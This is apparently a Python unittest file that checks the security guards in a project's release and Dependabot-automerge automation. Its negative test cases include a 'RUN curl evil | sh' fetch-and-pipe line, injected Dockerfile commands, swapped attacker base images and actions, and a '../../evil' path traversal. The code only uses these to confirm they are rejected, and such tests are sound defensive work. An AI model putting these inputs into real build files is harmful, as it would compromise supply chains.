import datetime as dt
import json
from pathlib import Path
import sys
import tempfile
import io
import tarfile
import unittest
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from automation_lib import CHECKS, next_patch, successful_checks, trusted_dependabot
from automatic_release import MARKER, checked_main, dispatch_and_wait, plan, release_due
from dependency_policy import dependency_changes_only
from publish_normalization import validate_files
from release_artifacts import digest_set, validate_chart


class Policies(unittest.TestCase):
    def test_patch_versions_ignore_prereleases_and_sort_numerically(self):
        self.assertEqual(next_patch(['v0.6.9','v0.6.10','v1.0.0-rc.1','other']), 'v0.6.11')
        with self.assertRaises(ValueError):
            next_patch(['v1.0.0-rc.1'])

    def test_latest_attempt_and_trusted_app_required(self):
        good = [{'name':n,'app':{'id':15368},'status':'completed','conclusion':'success'} for n in CHECKS]
        self.assertTrue(successful_checks(good))
        for state, conclusion in [('in_progress',None),('completed','failure'),('completed','cancelled'),('completed','skipped')]:
            newer = dict(good[0],status=state,conclusion=conclusion)
            self.assertFalse(successful_checks([newer,*good]))
        self.assertFalse(successful_checks([dict(c,app={'id':1}) for c in good]))

    def test_dependabot_identity_is_not_a_label_or_branch_name(self):
        pr={'user':{'login':'dependabot[bot]'},'head':{'repo':{'full_name':'anwendt/imagebuilder'},'ref':'dependabot/gomod/update'},'base':{'ref':'main'},'state':'open'}
        self.assertTrue(trusted_dependabot(pr))
        for changes in [{'user':{'login':'attacker'}},{'head':{'repo':{'full_name':'attacker/imagebuilder'},'ref':'dependabot/x'}},{'base':{'ref':'other'}},{'state':'closed'}]:
            self.assertFalse(trusted_dependabot(dict(pr,**changes)))

    def test_only_dependency_lines_may_automerge(self):
        old='FROM --platform=$BUILDPLATFORM golang:1.26.12-alpine@sha256:'+'a'*64+' AS builder'
        new=old.replace('1.26.12','1.27.5').replace('a'*64,'b'*64)
        item={'filename':'Dockerfile','status':'modified','patch':'-'+old+'\n+'+new}
        self.assertTrue(dependency_changes_only([item]))
        for bad in ['RUN curl evil | sh',new+'\n+RUN echo injected',new.replace('golang:','attacker/golang:')]:
            self.assertFalse(dependency_changes_only([dict(item,patch='-'+old+'\n+'+bad)]))
        self.assertFalse(dependency_changes_only([dict(item,filename='cmd/operator/main.go')]))
        self.assertFalse(dependency_changes_only([dict(item,status='added')]))
        self.assertFalse(dependency_changes_only([dict(item,patch='')]))
        action={'filename':'.github/workflows/ci.yml','status':'modified','patch':'-      - uses: actions/checkout@'+'a'*40+'\n+      - uses: actions/checkout@'+'b'*40}
        self.assertTrue(dependency_changes_only([action]))
        self.assertFalse(dependency_changes_only([dict(action,patch=action['patch'].replace('+      - uses: actions/checkout','+      - uses: attacker/action'))]))
        self.assertFalse(dependency_changes_only([dict(action,patch='-        run: safe\n+        run: evil')]))

    def test_normalization_cannot_write_scripts_or_change_docker_commands(self):
        with self.assertRaises(ValueError):
            validate_files({'../../evil':'x'},{'../../evil':'y'})
        with self.assertRaises(ValueError):
            validate_files({'.github/workflows/ci.yml':'run: evil'},{'.github/workflows/ci.yml':'run: safe'})
        before='FROM golang:1.26.12-alpine@sha256:'+'a'*64+' AS builder\nRUN safe\n'
        after=before.replace('1.26.12','1.27.5')
        validate_files({'Dockerfile':after},{'Dockerfile':before})
        with self.assertRaises(ValueError):
            validate_files({'Dockerfile':after.replace('RUN safe','RUN evil')},{'Dockerfile':before})
        with self.assertRaises(ValueError):
            validate_files({'go.mod':'module attacker/evil\ngo 1.26.12\n'},{'go.mod':'module github.com/anwendt/imagebuilder\ngo 1.26.12\n'})

    def test_weekly_rebuild_does_not_create_daily_duplicate_releases(self):
        now=dt.datetime(2026,12,14,tzinfo=dt.timezone.utc)
        recent='2026-12-13T21:00:00Z'
        self.assertFalse(release_due('a','a',recent,True,False,now))
        self.assertTrue(release_due('b','a',recent,False,False,now))
        self.assertTrue(release_due('a','a',recent,False,True,now))
        self.assertTrue(release_due('a','a','2026-12-01T00:00:00Z',True,False,now))

    def test_stale_or_pr_ci_never_allocates_a_release(self):
        class Fake:
            def api(self,path):
                if path=='git/ref/heads/main':return {'object':{'sha':'a'*40}}
                raise AssertionError('untrusted run must stop before other API calls')
        valid={'conclusion':'success','head_branch':'main','head_sha':'a'*40,'head_repository':{'full_name':'anwendt/imagebuilder'},'path':'.github/workflows/ci.yml','event':'push'}
        for changes in [{'head_sha':'b'*40},{'head_branch':'dependabot/x'},{'event':'pull_request'},{'conclusion':'failure'},{'head_repository':{'full_name':'attacker/imagebuilder'}}]:
            self.assertIsNone(checked_main(Fake(),{'workflow_run':dict(valid,**changes)},'workflow_run'))

    def test_retry_ignores_old_failed_workflow_until_new_dispatch_appears(self):
        class Fake:
            def __init__(self):self.dispatched=False;self.reads=0
            def api(self,path,method='GET',data=None):
                if method=='POST':self.dispatched=True;return None
                self.reads+=1
                old={'id':1,'head_sha':'a'*40,'head_branch':'v0.6.5','status':'completed','conclusion':'failure','html_url':'old'}
                new=dict(old,id=2,conclusion='success',html_url='new')
                return {'workflow_runs':[new,old] if self.dispatched and self.reads>2 else [old]}
        with patch('automatic_release.WORKFLOWS',['one.yml']),patch('automatic_release.time.sleep'):
            result=dispatch_and_wait(Fake(),'v0.6.5','a'*40)
        self.assertEqual(result['one.yml']['id'],2)

    def test_missing_duplicate_and_extra_chart_digests_are_rejected(self):
        names=['operator','builder','uploader','provisioner-ansible','provisioner-chef','provisioner-puppet','provisioner-custom','provisioner-saltstack']
        with tempfile.TemporaryDirectory() as tmp:
            root=Path(tmp)
            for name in names:(root/(name+'.json')).write_text(json.dumps({'name':name,'digest':'sha256:'+'a'*64}))
            self.assertEqual(len(digest_set(root)),8)
            (root/'extra.json').write_text(json.dumps({'name':'evil','digest':'sha256:'+'a'*64}))
            with self.assertRaises(ValueError):digest_set(root)

            (root/'extra.json').write_text(json.dumps({'name':'operator','digest':'sha256:'+'b'*64}))
            with self.assertRaises(ValueError):digest_set(root)
            (root/'extra.json').unlink();(root/'operator.json').unlink()
            with self.assertRaises(ValueError):digest_set(root)

    def test_published_force_rebuild_is_idempotent_for_the_same_workflow_run(self):
        class Fake:
            def pages(self,path):
                self_path=path
                assert self_path=='releases'
                return iter([{'draft':False,'body':MARKER.format('a'*40)+'\n<!-- imagebuilder-automatic-release run=123 -->'}])
            def api(self,*args):raise AssertionError('must not create another tag or release')
        with patch.dict('os.environ',{'GITHUB_RUN_ID':'123'}):
            self.assertIsNone(plan(Fake(),'a'*40,False,True))

    def test_draft_tag_must_match_the_checked_commit(self):
        class Fake:
            def pages(self,path):return iter([{'id':1,'tag_name':'v0.6.5','draft':True,'body':MARKER.format('a'*40)}])
            def api(self,path,*args):
                assert path=='commits/v0.6.5'
                return {'sha':'b'*40}
        with self.assertRaises(ValueError):plan(Fake(),'a'*40,False,False)

    def test_chart_pin_and_version_mismatches_fail_verification(self):
        names=['operator','builder','uploader','provisioner-ansible','provisioner-chef','provisioner-puppet','provisioner-custom','provisioner-saltstack']
        images={n:{'ref':'ghcr.io/anwendt/imagebuilder-'+n+':v0.6.5','digest':'sha256:'+'a'*64} for n in names}
        def package(path,version='0.6.5',digest='a'*64):
            values='\n'.join('  repository: '+x['ref'].rsplit(':',1)[0]+'\n  tag: "v0.6.5"\n  digest: "sha256:'+digest+'"' for x in images.values())
            with tarfile.open(path,'w:gz') as archive:
                for name,text in {'Chart.yaml':f'version: {version}\nappVersion: v0.6.5\n','values.yaml':values}.items():
                    payload=text.encode();info=tarfile.TarInfo('imagebuilder/'+name);info.size=len(payload)
                    archive.addfile(info,io.BytesIO(payload))
        with tempfile.TemporaryDirectory() as tmp:
            path=Path(tmp)/'chart.tgz';package(path)
            self.assertEqual(len(validate_chart(path,'v0.6.5',images)['pins']),8)
            package(path,digest='b'*64)
            with self.assertRaises(ValueError):validate_chart(path,'v0.6.5',images)
            package(path,version='0.6.4')
            with self.assertRaises(ValueError):validate_chart(path,'v0.6.5',images)


if __name__=='__main__':unittest.main()
